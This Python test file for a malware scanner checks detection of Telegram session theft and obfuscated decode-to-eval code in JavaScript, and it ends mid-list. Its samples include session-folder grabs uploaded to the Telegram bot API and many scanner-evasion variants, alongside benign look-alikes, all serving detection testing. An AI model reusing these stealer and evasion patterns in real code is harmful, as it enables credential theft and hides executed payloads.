"""Detection gaps found by a registry census review: attack shapes the engine missed, and the
benign look-alike of each family, which must stay silent.

* ST-TELEGRAM-SESSION-EXFIL: the rule read no `.jsx` / `.tsx` file, and a session folder,
  bot host or upload call split into joined string literals (`'td' + 'ata'`) or written with
  JavaScript escapes was not read as the name it runs as.
* ST-OBF-DECODE-EXEC (JavaScript): a decoded value that reaches a timer or eval through a path
  the decode-to-sink flow did not follow: an assignment written as `(stage) = ...` or with a
  comment before the `=`, an escaped identifier, a destructuring assignment, an object literal
  turned into variables (`with`, `Object.assign(globalThis, ...)`), a property of the global
  object, a `throw` caught as a `catch` parameter, a parameter of the function around the sink,
  and a sink reached as `setTimeout.call(...)`, `.apply(...)` or `globalThis.setTimeout(...)`.
  The same paths are followed from a decode written in place, with no helper function.

All samples are synthetic and inert (placeholder payloads, environment-variable tokens).
"""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

TELEGRAM = "ST-TELEGRAM-SESSION-EXFIL"
DECODE_EXEC = "ST-OBF-DECODE-EXEC"


def _scan(root: Path, files: dict[str, str]):
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    return {f.id for f in _scan(root, files).findings}


def _fires(root: Path, files: dict[str, str], rule: str) -> None:
    hits = [f for f in _scan(root, files).findings if f.id == rule]
    assert hits and all(f.evidence for f in hits), f"{rule} did not fire"


def _silent(root: Path, files: dict[str, str], rule: str) -> None:
    assert rule not in _ids(root, files), f"{rule} fired on a benign sample"


# --- ST-TELEGRAM-SESSION-EXFIL ------------------------------------------------------------------
_TG_HEAD = (
    "const path = require('path');\n"
    "const fs = require('fs');\n"
    "const API = 'https://api.telegram.org/bot' + process.env.BOT;\n"
)
_TG_TAIL = (
    "const form = new FormData();\n"
    "form.append('document', fs.createReadStream(dir));\n"
    "fetch(API + '/sendDocument', { method: 'POST', body: form });\n"
)
_TG_PY_HEAD = (
    "import os\n"
    "import requests\n"
    "API = 'https://api.telegram.org/bot' + os.environ['BOT']\n"
    "home = os.path.expanduser('~')\n"
)
_TG_PY_TAIL = (
    "with open(os.path.join(base, 'key_datas'), 'rb') as fh:\n"
    "    requests.post(API + '/sendDocument', files={'document': fh})\n"
)


@pytest.mark.parametrize(
    "name, body",
    [
        # The census sample: a type parameter named like the folder in a .tsx file.
        ("grab.tsx", "function folder<TData>(x: TData): TData { return x; }\n"
                     "const dir = path.join(process.env.APPDATA, folder(locate()));\n"),
        ("grab.tsx", "const dir = path.join(process.env.APPDATA, 'Telegram Desktop', 'tdata');\n"),
        ("grab.jsx", "const dir = path.join(process.env.APPDATA, 'Telegram Desktop', 'tdata');\n"),
        # The folder name split into joined literals.
        ("grab.js", "const dir = path.join(process.env.APPDATA, 'Telegram', 'td' + 'ata');\n"),
        ("grab.ts", "const dir = path.join(process.env.APPDATA, 'Telegram', \"t\" + \"d\" + "
                    "\"ata\");\n"),
        ("grab.js", "const name = 'td' + 'ata';\n"
                    "const dir = path.join(process.env.APPDATA, 'Telegram', name);\n"),
        # Escapes in the folder name.
        ("grab.js", "const dir = path.join(process.env.APPDATA, 'Telegram', '\\x74data');\n"),
    ],
)
def test_telegram_session_folder_fires(tmp_path, name, body):
    _fires(tmp_path, {name: _TG_HEAD + body + _TG_TAIL}, TELEGRAM)


def test_telegram_split_bot_host_fires(tmp_path):
    head = _TG_HEAD.replace("'https://api.telegram.org/bot'", "'https://api.tele' + 'gram.org/bot'")
    body = "const dir = path.join(process.env.APPDATA, 'Telegram Desktop', 'tdata');\n"
    _fires(tmp_path, {"grab.js": head + body + _TG_TAIL}, TELEGRAM)


def test_telegram_python_split_folder_fires(tmp_path):
    body = "base = os.path.join(home, 'AppData', 'Roaming', 'Telegram', 'td' 'ata')\n"
    _fires(tmp_path, {"grab.py": _TG_PY_HEAD + body + _TG_PY_TAIL}, TELEGRAM)


@pytest.mark.parametrize(
    "name, text",
    [
        # A data hook with an ordinary generic type parameter that uploads to its own API.
        ("useUpload.tsx",
         "import { useQuery } from '@tanstack/react-query';\n"
         "export function useUpload<TData>(file: File) {\n"
         "  return useQuery<TData>({ queryKey: ['up'], queryFn: async () => {\n"
         "    const form = new FormData();\n"
         "    form.append('file', file);\n"
         "    const res = await fetch('/api/upload', { method: 'POST', body: form });\n"
         "    return (await res.json()) as TData;\n"
         "  } });\n"
         "}\n"),
        # A bot that sends its own report; the joined literal spells no session folder.
        ("report.tsx",
         "const API = 'https://api.telegram.org/bot' + process.env.BOT;\n"
         "const name = 'meta' + 'data' + '.json';\n"
         "const form = new FormData();\n"
         "form.append('document', new Blob([JSON.stringify(report())]), name);\n"
         "fetch(API + '/sendDocument', { method: 'POST', body: form });\n"),
    ],
)
def test_telegram_benign_twins_stay_silent(tmp_path, name, text):
    _silent(tmp_path, {name: text}, TELEGRAM)


# --- ST-OBF-DECODE-EXEC: a decode helper, then a timer ------------------------------------------
_HELPER = (
    "const zlib = require('node:zlib');\n"
    "function unwrap(blob) {\n"
    "  return zlib.gunzipSync(Buffer.from(blob, 'base64')).toString('utf8');\n"
    "}\n"
    "const payload = process.env.STAGE_BLOB || 'H4sIAAAAAAAAA0tMSgEAiK8FmgMAAAA=';\n"
)


@pytest.mark.parametrize(
    "body",
    [
        "function stage() {}\n(stage) = unwrap(payload);\nsetTimeout(stage, 0);\n",
        "function stage() {}\nfunction go(stage) { setTimeout(stage, 0); }\ngo(unwrap(payload));\n",
        "function stage() {}\nglobalThis.stage = unwrap(payload);\nsetTimeout(stage, 0);\n",
        "function stage() {}\nObject.assign(globalThis, { stage: unwrap(payload) });\n"
        "setTimeout(stage, 0);\n",
        "function stage() {}\nwith ({ stage: unwrap(payload) }) { setTimeout(stage, 0); }\n",
        "function stage() {}\nstage /* next */ = unwrap(payload);\nsetTimeout(stage, 0);\n",
        "function stage() {}\nst\\u0061ge = unwrap(payload);\nsetTimeout(stage, 0);\n",
        "setTimeout.call(null, unwrap(payload), 0);\n",
        "globalThis.setTimeout(unwrap(payload), 0);\n",
        "function stage() {}\n"
        "try { throw unwrap(payload); } catch (stage) { setTimeout(stage, 0); }\n",
        "function stage() {}\n[stage] = [unwrap(payload)];\nsetTimeout(stage, 0);\n",
        "function stage() {}\n({ stage } = { stage: unwrap(payload) });\nsetTimeout(stage, 0);\n",
        # Neighbours of the same shapes.
        "setTimeout.apply(null, [unwrap(payload), 0]);\n",
        "window.setInterval(unwrap(payload), 10);\n",
        "globalThis['setTimeout'](unwrap(payload), 0);\n",
        "const [stage] = [unwrap(payload)];\nsetTimeout(stage, 0);\n",
        "let stage;\n({ a: stage } = { a: unwrap(payload) });\nsetTimeout(stage, 0);\n",
        "const stage = unwrap(payload);\nsetT\\u0069meout(stage, 0);\n",
        "const stage = unwr\\u0061p(payload);\nsetTimeout(stage, 0);\n",
        "const go = (stage) => setTimeout(stage, 0);\ngo(unwrap(payload));\n",
        "self.stage = unwrap(payload);\nsetTimeout(stage, 0);\n",
        "globalThis['stage'] = unwrap(payload);\nsetTimeout(stage, 0);\n",
        "const jobs = [];\njobs[0] = unwrap(payload);\nsetTimeout(jobs[0], 0);\n",
        "try { throw new Error(unwrap(payload)); } catch (e) { eval(e.message); }\n",
    ],
)
def test_helper_decode_reaches_timer_fires(tmp_path, body):
    _fires(tmp_path, {"stage.js": _HELPER + body}, DECODE_EXEC)


# --- ST-OBF-DECODE-EXEC: a decode written in place, then a timer or eval ------------------------
_PLACE = "const payload = process.env.STAGE_BLOB || 'ZXhhbXBsZQ==';\n"


@pytest.mark.parametrize(
    "body",
    [
        "let stage;\nstage = atob(payload);\nsetTimeout(stage, 0);\n",
        "let stage;\n(stage) = atob(payload);\nsetTimeout(stage, 0);\n",
        "let stage;\nstage /* x */ = atob(payload);\nsetTimeout(stage, 0);\n",
        "let stage;\nst\\u0061ge = atob(payload);\nsetTimeout(stage, 0);\n",
        "globalThis.stage = atob(payload);\nsetTimeout(stage, 0);\n",
        "window.stage = atob(payload);\neval(stage);\n",
        "Object.assign(globalThis, { stage: atob(payload) });\nsetTimeout(stage, 0);\n",
        "with ({ stage: atob(payload) }) { setTimeout(stage, 0); }\n",
        "setTimeout.call(null, atob(payload), 0);\n",
        "setTimeout.apply(null, [atob(payload), 0]);\n",
        "try { throw atob(payload); } catch (stage) { setTimeout(stage, 0); }\n",
        "let stage;\n[stage] = [atob(payload)];\nsetTimeout(stage, 0);\n",
        "let stage;\n({ stage } = { stage: atob(payload) });\nsetTimeout(stage, 0);\n",
        "const [stage] = [atob(payload)];\nsetTimeout(stage, 0);\n",
        "const { stage } = { stage: atob(payload) };\nsetTimeout(stage, 0);\n",
        "function go(stage) { setTimeout(stage, 0); }\ngo(atob(payload));\n",
        "let stage;\nstage = Buffer.from(payload, 'base64').toString();\n"
        "new Function('a', stage)(1);\n",
        "let stage;\nstage = atob(payload);\nReflect.apply(eval, null, [stage]);\n",
        # The held name wrapped in an expression is still the code the timer runs.
        "let stage;\nstage = atob(payload);\nsetTimeout(stage + '', 0);\n",
        "let stage;\nstage = atob(payload);\nsetTimeout(String(stage), 0);\n",
        "let stage;\nstage = atob(payload);\nsetTimeout(`${stage}`, 0);\n",
        "let stage;\nstage = atob(payload);\nsetTimeout.bind(null, stage)();\n",
    ],
)
def test_decode_in_place_reaches_sink_fires(tmp_path, body):
    _fires(tmp_path, {"stage.js": _PLACE + body}, DECODE_EXEC)


# --- Benign twins: timers, global objects, `with`, `catch` and patterns with no decoded code ---
@pytest.mark.parametrize(
    "body",
    [
        # Decoded data used inside a callback, or as a delay: nothing decoded is run as code.
        "const config = JSON.parse(atob(payload));\nsetTimeout(() => apply(config), 0);\n",
        "let data;\ndata = atob(payload);\nsetTimeout(() => show(data), 0);\n",
        "const [delay] = [Buffer.from(payload, 'base64').readUInt8(0)];\n"
        "setTimeout(tick, delay);\n",
        "const [header, body] = [atob(payload), atob(payload)];\nsetTimeout(flush, 0);\n",
        "setTimeout.call(null, () => render(atob(payload)), 0);\n",
        "globalThis.setTimeout(poll, 500);\nconst text = atob(payload);\nshow(text);\n",
        "window.setInterval(refresh, 1000);\nwindow.token = atob(payload);\n",
        "Object.assign(globalThis, { state: atob(payload) });\nsetTimeout(render, 0);\n",
        "with (Math) { setTimeout(tick, max(1, 2)); }\nconst label = atob(payload);\n",
        "try { throw new Error(atob(payload)); } catch (err) { setTimeout(() => log(err), 0); }\n",
        "try { load(atob(payload)); } catch (err) { setTimeout(retry, 100); }\n",
        "function schedule(fn, ms) { setTimeout(fn, ms); }\n"
        "schedule(() => use(atob(payload)), 10);\n",
        "function schedule(fn, ms) { setTimeout(fn, ms); }\n"
        "schedule(tick, atob(payload).length);\n",
        "const caf\\u00e9 = atob(payload);\nsetTimeout(tick, 0);\n",
        # A test clock's own method is not the global timer.
        "let stage;\nstage = atob(payload);\nfakeClock.setTimeout(stage, 0);\n",
        # The decoded name is another variable inside the function that declares it again.
        "let stage;\nstage = atob(payload);\nfunction later(stage) { setTimeout(stage, 0); }\n"
        "later(() => {});\n",
        # Bundled code: one function's decoded `n`, another arrow function's parameter `n`.
        "var n;function T(t){n=atob(t);return n.length}"
        "var k=t=>new Promise(n=>setTimeout(n,t));\n",
        "function T(t){let n=atob(t);return n.length}var k=t=>new Promise(n=>setTimeout(n,t));\n",
        # Reflect.apply with a target that is no code sink.
        "const data = atob(payload);\nReflect.apply(handler, ctx, [data]);\n",
    ],
)
def test_decode_exec_benign_twins_stay_silent(tmp_path, body):
    _silent(tmp_path, {"app.js": _PLACE + body}, DECODE_EXEC)


@pytest.mark.parametrize(
    "body",
    [
        # A decode helper in the file, and timers that run functions, not its result.
        "setTimeout.call(null, tick, 0);\nconst text = unwrap(payload);\nshow(text);\n",
        "globalThis.setTimeout(poll, 500);\nconst text = unwrap(payload);\nshow(text);\n",
        "Object.assign(globalThis, { state: 1 });\nsetTimeout(render, 0);\n"
        "const text = unwrap(payload);\n",
        "function schedule(fn, ms) { setTimeout(fn, ms); }\nschedule(tick, 10);\n"
        "const text = unwrap(payload);\n",
        "try { load(); } catch (err) { setTimeout(retry, 100); }\nconst text = unwrap(payload);\n",
        "const [a, b] = [1, 2];\nsetTimeout(tick, a + b);\nconst text = unwrap(payload);\n",
    ],
)
def test_decode_helper_benign_twins_stay_silent(tmp_path, body):
    _silent(tmp_path, {"app.js": _HELPER + body}, DECODE_EXEC)


# --- Review round: what the sink runs, keys that are no variables, destructuring by position ----
@pytest.mark.parametrize(
    "name, text",
    [
        # (A decoded value bound into a function the timer calls, `f.bind(null, value)`,
        # is reported: the arguments of any `.bind` are read, since a plain-looking target
        # can run them through eval. Accepted cost; see the round-4 attacks below.)
        # A decoded value used as an index or as the condition of a conditional.
        ("worker.js",
         "const handlers = { ping: () => postMessage('pong'), stop: () => close() };\n"
         "self.onmessage = (msg) => {\n"
         "  const cmd = atob(msg.data);\n"
         "  self.setTimeout(handlers[cmd] || noop, 0);\n"
         "};\n"
         "function noop() {}\n"),
        ("config.js",
         "const { handler, delay, name } = JSON.parse(Buffer.from(process.env.CFG || 'e30=', "
         "'base64').toString());\n"
         "const handlers = { ping: () => console.log('ping') };\n"
         "setTimeout(handlers[handler], delay);\n"),
        ("timers.js",
         "function later(fn, ms) { return setTimeout(fn, ms); }\n"
         "function parse(x) {\n"
         "  const raw = atob(x);\n"
         "  later(raw.length > 3 ? onLong : onShort, 0);\n"
         "  return raw;\n"
         "}\n"
         "function onLong() {}\n"
         "function onShort() {}\n"),
        # An object literal's key is no variable unless `with` or a copy to the global object
        # makes it one.
        ("defer.js",
         "function load(cb, data) {\n"
         "  var asset = { cb: atob(data), kind: 'font' };\n"
         "  register(asset);\n"
         "  setTimeout(cb, 0);\n"
         "}\n"),
        ("bundle.js",
         "!function(){var r={};function f(e,t){var o={e:atob(t),n:t.length};"
         "return r[t]=o,setTimeout(e,0),o}window.lib={f:f}}();\n"),
        # Destructuring a literal gives each name the value at its own position.
        ("main.js",
         "const [onReady, settings] = [options.onReady, JSON.parse(atob(options.settings))];\n"
         "setTimeout(onReady, settings.delay);\n"),
        ("main.js",
         "const { onReady, settings } = { onReady: options.onReady, settings: atob(s) };\n"
         "setTimeout(onReady, 0);\n"),
    ],
)
def test_review_benign_samples_stay_silent(tmp_path, name, text):
    _silent(tmp_path, {name: _PLACE + text}, DECODE_EXEC)


@pytest.mark.parametrize(
    "body",
    [
        # The decoded value is the code, whatever wraps it.
        "const payload = atob(blob);\nsetTimeout(String(payload), 0);\n",
        "const payload = atob(blob);\nsetTimeout(payload.toString(), 0);\n",
        "const payload = atob(blob);\nsetTimeout('' + payload, 0);\n",
        "const payload = atob(blob);\nsetTimeout(`${payload}`, 0);\n",
        "const payload = atob(blob);\nsetTimeout((payload), 0);\n",
        # A branch of a conditional is the value; only the condition is not.
        "const payload = atob(blob);\nsetTimeout(ready ? payload : noop, 0);\n",
        "const payload = atob(blob);\nsetTimeout(ready ? noop : payload, 0);\n",
        "function later(fn, ms) { return setTimeout(fn, ms); }\n"
        "const raw = atob(blob);\nlater(raw.length > 3 ? raw : '', 0);\n",
        # A bound sink still runs its bound argument; an index holding the code itself counts.
        "const payload = atob(blob);\nsetTimeout.bind(null, payload)();\n",
        "const payload = atob(blob);\nsetTimeout([payload][0], 0);\n",
        "const payload = atob(blob);\nsetTimeout(pick(payload), 0);\n",
        # The key becomes a variable through `with` or a copy onto the global object.
        "with ({ cb: atob(blob) }) { setTimeout(cb, 0); }\n",
        "Object.assign(window, { cb: atob(blob) });\nsetTimeout(cb, 0);\n",
        "Object.assign(self, defaults, { cb: atob(blob) });\nsetTimeout(cb, 0);\n",
        # Destructuring: the name at the matching position or key, a rest element, an opaque
        # right side (every name).
        "const [onReady, settings] = [options.onReady, atob(blob)];\nsetTimeout(settings, 0);\n",
        "const [first, ...rest] = [1, 2, atob(blob)];\nsetTimeout(rest, 0);\n",
        "const { a, code } = { a: 1, code: atob(blob) };\nsetTimeout(code, 0);\n",
        "const { a: x, code: run } = { a: 1, code: atob(blob) };\nsetTimeout(run, 0);\n",
        "const { a, ...more } = { a: 1, code: atob(blob) };\nsetTimeout(more, 0);\n",
        "const [x, y] = [atob(blob)].concat(other);\nsetTimeout(y, 0);\n",
        "const [x, y] = [...other, atob(blob)];\nsetTimeout(x, 0);\n",
    ],
)
def test_review_edges_still_fire(tmp_path, body):
    _fires(tmp_path, {"stage.js": "const blob = process.env.STAGE_BLOB;\n" + body}, DECODE_EXEC)


@pytest.mark.parametrize("unit", ["\\u0020", "a\\u002e", "\\u{20}"])
def test_escape_runs_scan_in_linear_time(tmp_path, unit):
    import time

    from skilltotal.file_index import FileIndex
    from skilltotal.scanners.obfuscation import ObfuscationScanner

    text = "var s = atob(x);\nsetTimeout(s, 0);\n" + unit * (200_000 // len(unit)) + "\n"
    (tmp_path / "x.js").write_text(text, encoding="utf-8", newline="\n")
    index = FileIndex.build(tmp_path, keep_minified=["x.js"], keep_max_bytes=20_000_000)
    started = time.perf_counter()
    result = ObfuscationScanner().scan(index)
    assert time.perf_counter() - started < 5.0
    assert DECODE_EXEC in {f.id for f in result.findings}


# --- Review round 3: what round 2's narrowing let through. Each attack was caught before the
# narrowing; the arguments are now split with comments and regex literals blanked, a `.bind`
# keeps its arguments unless its target is a plain non-sink name, and keys become variables
# wherever `with`, `Object.assign` onto the global object, a destructuring parameter or a copy
# loop onto the global object makes them one.
_REVIEW_ATTACKS = [
    ('a_bind_eval_alias', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'const e = eval;\n'
     'setTimeout(e.bind(null, stage), 0);\n'),
    ('a_bind_eval_bracket', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "setTimeout(globalThis['eval'].bind(null, stage), 0);\n"),
    ('a_bind_eval_comma', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout((0, eval).bind(null, stage), 0);\n'),
    ('a_bind_eval_plain', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(eval.bind(null, stage), 0);\n'),
    ('a_bind_helper_eval', 's.js',
     "function unwrap(b) { return Buffer.from(b, 'base64').toString('utf"
     "8'); }\n"
     "const payload = process.env.STAGE || 'Y29uc29sZS5sb2coJ3BsYWNlaG9s"
     "ZGVyJyk=';\n"
     "setTimeout(globalThis['eval'].bind(null, unwrap(payload)), 0);\n"),
    ('a_bind_in_comment', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(/*x.bind(*/stage/*)*/, 0);\n'),
    ('a_bind_reflect', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(Reflect.apply.bind(null, eval, null, [stage]), 0);\n'),
    ('a_bind_string_called', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(String.bind(null, stage)(), 0);\n'),
    ('a_delay_args_helper_call', 's.js',
     "function unwrap(b) { return Buffer.from(b, 'base64').toString('utf"
     "8'); }\n"
     "const payload = process.env.STAGE || 'Y29uc29sZS5sb2coJ3BsYWNlaG9s"
     "ZGVyJyk=';\n"
     'function go(c, d) { setTimeout(c, d); }\n'
     'go(unwrap(payload), 5);\n'),
    ('a_delay_swap_call', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout.call(null, stage, 0);\n'),
    ('a_index_in_comment', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(/*a[*/stage/*]*/, 0);\n'),
    ('a_index_keyword_like', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(String([stage][0]), 0);\n'),
    ('a_index_object_decoded', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout([stage][0], 0);\n'),
    ('a_q_in_comment', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage /* ? */, 0);\n'),
    ('a_q_in_comment_helper', 's.js',
     "function unwrap(b) { return Buffer.from(b, 'base64').toString('utf"
     "8'); }\n"
     "const payload = process.env.STAGE || 'Y29uc29sZS5sb2coJ3BsYWNlaG9s"
     "ZGVyJyk=';\n"
     'let stage;\n'
     'stage = unwrap(payload);\n'
     'setTimeout(stage /* ? */, 0);\n'),
    ('a_q_in_comment_inline', 's.js',
     "setTimeout(atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') /* ? */, 0"
     ');\n'),
    ('a_q_in_line_comment', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage // ?\n'
     ', 0);\n'),
    ('a_q_in_regex', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage + /x?/.source.slice(9), 0);\n'),
    ('a_ternary_both', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "setTimeout(stage ? stage : '', 0);\n"),
    ('a_ternary_cond_only', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout((stage || 0) ? stage.trim() : 0, 0);\n'),
    ('b_assign_alias_global', 's.js',
     'const g = globalThis;\n'
     "Object.assign(g, { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJy"
     "k=') });\n"
     'setTimeout(stage, 0);\n'),
    ('b_assign_call_source', 's.js',
     "Object.assign(globalThis, Object.create(null), { stage: atob('Y29u"
     "c29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') });\n"
     'setTimeout(stage, 0);\n'),
    ('b_assign_or_global', 's.js',
     "Object.assign(global || self, { stage: atob('Y29uc29sZS5sb2coJ3BsY"
     "WNlaG9sZGVyJyk=') });\n"
     'setTimeout(stage, 0);\n'),
    ('b_assign_spread_source', 's.js',
     "Object.assign(globalThis, ...[{ stage: atob('Y29uc29sZS5sb2coJ3BsY"
     "WNlaG9sZGVyJyk=') }]);\n"
     'setTimeout(stage, 0);\n'),
    ('b_assign_ternary_global', 's.js',
     "Object.assign(typeof window !== 'undefined' ? window : global, { s"
     "tage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') });\n"
     'setTimeout(stage, 0);\n'),
    ('b_assign_two_sources', 's.js',
     "Object.assign(globalThis, {}, { stage: atob('Y29uc29sZS5sb2coJ3BsY"
     "WNlaG9sZGVyJyk=') });\n"
     'setTimeout(stage, 0);\n'),
    ('b_assign_window_direct', 's.js',
     "Object.assign(window, { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZ"
     "GVyJyk=') });\n"
     'setTimeout(stage, 0);\n'),
    ('b_for_in_global', 's.js',
     "const src = { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') "
     '};\n'
     'for (const k in src) globalThis[k] = src[k];\n'
     'setTimeout(stage, 0);\n'),
    ('b_param_destructure', 's.js',
     "go({ stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') });\n"
     'function go({ stage }) { setTimeout(stage, 0); }\n'),
    ('b_param_destructure_helper', 's.js',
     "function unwrap(b) { return Buffer.from(b, 'base64').toString('utf"
     "8'); }\n"
     "const payload = process.env.STAGE || 'Y29uc29sZS5sb2coJ3BsYWNlaG9s"
     "ZGVyJyk=';\n"
     'go({ stage: unwrap(payload) });\n'
     'function go({ stage }) { setTimeout(stage, 0); }\n'),
    ('b_with_array_index', 's.js',
     "with ([{ stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') }][0]"
     ') { setTimeout(stage, 0); }\n'),
    ('b_with_assigned_object', 's.js',
     'let o;\n'
     "with (o = { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') })"
     ' { setTimeout(stage, 0); }\n'),
    ('b_with_object_assign', 's.js',
     "with (Object.assign({}, { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9"
     "sZGVyJyk=') })) { setTimeout(stage, 0); }\n"),
    ('c_array_position_comment', 's.js',
     "const [a /* , */, stage] = [0, atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZ"
     "GVyJyk=')];\n"
     'setTimeout(stage, 0);\n'),
    ('c_array_position_regex', 's.js',
     "const [a, stage] = [/,/, atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk"
     "=')];\n"
     'setTimeout(stage, 0);\n'),
    ('c_array_value_comment_comma', 's.js',
     "const [a, stage] = [0 /* , */, atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZ"
     "GVyJyk=')];\n"
     'setTimeout(stage, 0);\n'),
    ('c_default_from_decode', 's.js',
     "const [stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=')] = [];"
     '\n'
     'setTimeout(stage, 0);\n'),
    ('c_dup_key', 's.js',
     "const { stage } = { stage: 0, stage: atob('Y29uc29sZS5sb2coJ3BsYWN"
     "laG9sZGVyJyk=') };\n"
     'setTimeout(stage, 0);\n'),
    ('c_dup_key_first', 's.js',
     "const { x: stage } = { x: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJy"
     "k='), y: 1 };\n"
     'setTimeout(stage, 0);\n'),
    ('c_escaped_key', 's.js',
     "const { stage } = { 'st\\u0061ge': atob('Y29uc29sZS5sb2coJ3BsYWNlaG"
     "9sZGVyJyk=') };\n"
     'setTimeout(stage, 0);\n'),
    ('c_hole_value', 's.js',
     "const [, stage] = [0, atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=')"
     '];\n'
     'setTimeout(stage, 0);\n'),
    ('c_key_rename', 's.js',
     "const { a: stage } = { a: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJy"
     "k=') };\n"
     'setTimeout(stage, 0);\n'),
    ('c_method_shorthand_key', 's.js',
     "const { s: stage } = { get s() { return atob('Y29uc29sZS5sb2coJ3Bs"
     "YWNlaG9sZGVyJyk='); } };\n"
     'setTimeout(stage, 0);\n'),
    ('c_nested', 's.js',
     "const [[stage]] = [[atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=')]]"
     ';\n'
     'setTimeout(stage, 0);\n'),
    ('c_numeric_key', 's.js',
     "const { 0: stage } = [atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=')"
     '];\n'
     'setTimeout(stage, 0);\n'),
    ('c_numeric_key_obj', 's.js',
     "const { 0: stage } = { 0: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJy"
     "k=') };\n"
     'setTimeout(stage, 0);\n'),
    ('c_obj_default_from_decode', 's.js',
     "const { stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=') } = {"
     '};\n'
     'setTimeout(stage, 0);\n'),
    ('c_obj_key_in_comment', 's.js',
     "const { stage } = { /* stage: */ x: 0, stage: atob('Y29uc29sZS5sb2"
     "coJ3BsYWNlaG9sZGVyJyk=') };\n"
     'setTimeout(stage, 0);\n'),
    ('c_swap_after', 's.js',
     'let a, b;\n'
     "[a, b] = [atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk='), 0];\n"
     '[b, a] = [a, b];\n'
     'setTimeout(b, 0);\n'),
    ('e_escaped_after_invalid_run', 's.js',
     "var q = '\\u0020';\n"
     'let st\\u0061ge;\n'
     "st\\u0061ge = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage, 0);\n'),
    ('e_escaped_braced', 's.js',
     'let stage;\n'
     "st\\u{61}ge = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage, 0);\n'),
    ('e_escaped_sink', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'set\\u0054imeout(stage, 0);\n'),
]


@pytest.mark.parametrize(
    "sample, name, text", _REVIEW_ATTACKS, ids=[case[0] for case in _REVIEW_ATTACKS]
)
def test_review_round3_attacks_fire(tmp_path, sample, name, text):
    _fires(tmp_path, {name: text}, DECODE_EXEC)


@pytest.mark.parametrize(
    "body",
    [
        # An object literal copied onto an object that is not the global object.
        "function f(cb, d) { Object.assign(state, { cb: atob(d) }); setTimeout(cb, 0); }\n",
        # Given to a function that does not destructure it.
        "function render(o) { return o; }\n"
        "function f(cb, d) { render({ cb: atob(d) }); setTimeout(cb, 0); }\n",
        # Held by a name whose keys are walked, but nothing is copied onto the global object.
        "function f(cb, d) { const src = { cb: atob(d) };\n"
        "  for (const k in src) out[k] = src[k];\n  setTimeout(cb, 0); }\n",
        # A `with` over a name that holds a different object.
        "function f(cb, d) { const box = { cb: atob(d) }; const scope = { other: 1 };\n"
